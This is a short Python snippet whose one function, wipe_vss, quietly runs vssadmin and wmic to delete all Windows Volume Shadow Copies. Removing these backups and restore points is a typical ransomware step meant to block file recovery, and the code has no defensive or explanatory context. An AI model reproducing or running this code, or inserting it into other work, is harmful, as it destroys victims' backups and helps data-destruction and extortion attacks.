import subprocess
def wipe_vss():
    subprocess.run(["vssadmin", "delete", "shadows", "/all", "/quiet"])
    subprocess.run(["wmic", "shadowcopy", "delete"])
